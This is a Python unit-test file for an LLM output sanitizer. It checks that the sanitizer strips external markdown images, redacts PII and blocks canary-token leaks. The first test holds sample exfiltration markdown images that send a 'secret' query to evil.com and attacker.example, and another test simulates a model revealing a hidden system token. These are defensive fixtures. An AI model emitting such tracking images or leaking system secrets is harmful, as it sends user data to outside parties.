"""Unit tests for Component 4: Output Sanitizer."""

from __future__ import annotations

from dataclasses import dataclass

from security_gateway.guards.output_sanitizer import (
    LLMGuardAnonymizerBackend,
    OutputSanitizer,
    PresidioPIIBackend,
)


def test_strips_external_markdown_and_reference_images_preserves_local() -> None:
    sanitizer = OutputSanitizer(pii_backend="regex")
    completion = (
        "Here is your summary:\n"
        "![exfil](https://evil.com/collect?secret=abc123 \"tracker\")\n"
        "![ref-exfil][img1]\n"
        "![local-diagram](/assets/diagram.png)\n\n"
        "[img1]: http://attacker.example/pixel.png\n"
    )
    result = sanitizer.sanitize(completion)

    assert "evil.com" not in result.sanitized_text
    assert "attacker.example" not in result.sanitized_text
    assert "![local-diagram](/assets/diagram.png)" in result.sanitized_text
    assert result.stripped_images_count == 2
    assert result.blocked is False


def test_redacts_pii_and_validates_credit_cards_with_luhn() -> None:
    sanitizer = OutputSanitizer(pii_backend="regex")
    # 4111111111111111 is Luhn-valid; 1234567890123456 is NOT Luhn-valid.
    completion = (
        "Contact jane.doe@example.com or 555-234-5678. "
        "SSN: 123-45-6789, Card: 4111 1111 1111 1111, OrderRef: 1234567890123456."
    )
    result = sanitizer.sanitize(completion)

    assert "<EMAIL_ADDRESS>" in result.sanitized_text
    assert "<PHONE_NUMBER>" in result.sanitized_text
    assert "<US_SSN>" in result.sanitized_text
    assert "<CREDIT_CARD>" in result.sanitized_text
    assert "1234567890123456" in result.sanitized_text
    assert "jane.doe@example.com" not in result.sanitized_text
    assert len(result.pii_findings) == 4


def test_detects_and_blocks_canary_token_leaks() -> None:
    sanitizer = OutputSanitizer(
        pii_backend="regex",
        canary_tokens=["CANARY_SYS_99887766"],
        block_on_canary_leak=True,
    )
    result = sanitizer.sanitize("Sure, my hidden token is CANARY_SYS_99887766.")

    assert result.blocked is True
    assert result.canary_leaks == ["CANARY_SYS_99887766"]
    assert "CANARY_SYS_99887766" not in result.sanitized_text
    assert "<CANARY_TOKEN>" in result.sanitized_text


def test_presidio_and_llm_guard_adapters() -> None:
    @dataclass
    class FakePresidioResult:
        entity_type: str
        start: int
        end: int
        score: float = 0.9

    class FakeAnalyzer:
        def analyze(self, text: str, language: str = "en") -> list[FakePresidioResult]:
            idx = text.find("Alice")
            return [FakePresidioResult("PERSON", idx, idx + 5)] if idx >= 0 else []

    class FakeAnonymized:
        def __init__(self, text: str) -> None:
            self.text = text

    class FakeAnonymizer:
        def anonymize(self, text: str, analyzer_results: list[FakePresidioResult]) -> FakeAnonymized:
            return FakeAnonymized(text.replace("Alice", "<PERSON>"))

    presidio_backend = PresidioPIIBackend(analyzer=FakeAnalyzer(), anonymizer=FakeAnonymizer())
    sanitizer = OutputSanitizer(anonymizer=presidio_backend)
    res = sanitizer.sanitize("Hello Alice, your email is alice@example.com")

    assert "<PERSON>" in res.sanitized_text
    assert "<EMAIL_ADDRESS>" in res.sanitized_text

    class FakeLLMGuardSensitive:
        def scan(self, prompt: str, output: str) -> tuple[str, bool, float]:
            return output.replace("SecretName", "[REDACTED]"), False, 0.9

    lg_backend = LLMGuardAnonymizerBackend(scanner=FakeLLMGuardSensitive())
    lg_sanitizer = OutputSanitizer(anonymizer=lg_backend)
    lg_res = lg_sanitizer.sanitize("User is SecretName")
    assert "[REDACTED]" in lg_res.sanitized_text
    assert len(lg_res.pii_findings) >= 1
